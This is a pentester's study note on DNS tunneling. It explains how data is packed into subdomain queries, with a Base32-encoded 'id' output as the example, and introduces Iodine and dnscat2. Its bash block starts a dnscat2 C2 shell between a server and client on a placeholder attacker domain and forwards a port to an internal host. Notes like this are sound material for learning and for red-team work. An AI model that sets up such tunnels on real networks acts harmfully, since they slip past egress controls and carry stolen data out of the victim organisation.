---
tags:
  - network
  - pivoting
  - dns
  - tunneling
---
# DNS Tunneling (dnscat2 & Iodine)

**DNS tunneling** encapsulates data inside DNS queries and responses—useful when outbound internet access is blocked but DNS queries are allowed (including via **recursive DNS queries**).

## Encoding Example
Subdomains carry encoded payloads (e.g., `uid=1001(regular) gid=999(regular)` encoded in Base32):
```text
OVUWIPJRGAYDCKDSMVTXK3DBOIUSAZ3JMQ6TSOJZFBZGKZ3VNRQXEKI.example.com
```

## DNS Header `OPCODE` Values
A 4-bit field defining the type of DNS query:
- `0` (`QUERY`) — Standard query (most common).
- `1` (`IQUERY`) — Inverse query (deprecated).
- `2` (`STATUS`) — Server status request.
- `4` (`NOTIFY`) — Zone change notification between servers.
- `5` (`UPDATE`) — Dynamic record update.

## Constraints & Best Practices
- Max **253 characters** per domain name.
- Max **63 characters** per subdomain label.
- Case-insensitive (use **Base32** encoding).
- Use **TXT** queries to maximize response payload size.

## Tools
- **Iodine:** Tunnels IPv4 traffic over DNS when direct internet access is blocked.
- **dnscat2:** Creates an encrypted C2 shell and port-forwarding tunnel over DNS.
```bash
# Server
./dnscat2.rb our-domain-server.org

# Client
./dnscat2 our-domain-server.org

# Forward local port 4444 on the server to 10.0.1.3:80 on the agent side
listen 4444 10.0.1.3:80
```

## Related
- [[Pivoting - Core Concepts]]
- [[ICMP Tunneling (Hans)]]